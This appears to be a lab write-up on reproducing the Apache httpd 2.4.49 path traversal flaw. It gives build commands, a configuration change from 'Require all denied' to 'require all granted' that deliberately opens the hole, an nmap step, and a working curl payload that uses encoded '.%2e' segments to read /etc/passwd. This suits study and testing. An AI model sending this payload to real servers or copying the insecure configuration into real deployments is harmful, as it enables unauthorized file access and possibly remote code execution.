
https://archive.apache.org/dist/httpd/httpd-2.4.49.tar.gz


## Box Setup

On an Ubuntu 18 box run the following commands:
```
sudo apt-get install build-essential
sudo apt install zlibc
sudo apt-get install libapr1-dev libaprutil1-dev
sudo apt-get install libpcre3-dev
sudo apt install zlib1g zlib1g-dev
wget http://www.zlib.net/zlib-1.2.11.tar.gz
tar -xvf zlib-1.2.11.tar.gz
cd zlib-1.2.11/
./configure --prefix=/usr/local
make
sudo make install
wget https://archive.apache.org/dist/httpd/httpd-2.4.49.tar.gz
tar -xvf httpd-2.4.49.tar.gz
cd httpd-2.4.49/
./configure --prefix=/usr/local/apache2 --enable-mods-shared=all --enable-deflate --enable-proxy --enable-proxy-balancer --enable-proxy-http
make
sudo make install
```

Then afterwards we will go into the conf file and make some changes to the configuration.

```
nano /usr/local/apache2/conf/httpd.conf
```

Change the following line:
```
<Directory />
    AllowOverride none
    Require all denied
</Directory>
```
It should say
```
require all granted
```

## Attack Performance:

The way this attack works is that a remote attacker can utilize a web request and create a file in the tmp directory for example and then will be able to create a reverse shell, or output files.


First the attacker can Nmap scan to ensure that the target is of the correct version. This can be done with the following command:

`nmap [ip]` 

Next a curl command will have to be crafted, as follows:

`curl -v http://[ip]:[port]/cgi-bin//cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd`  

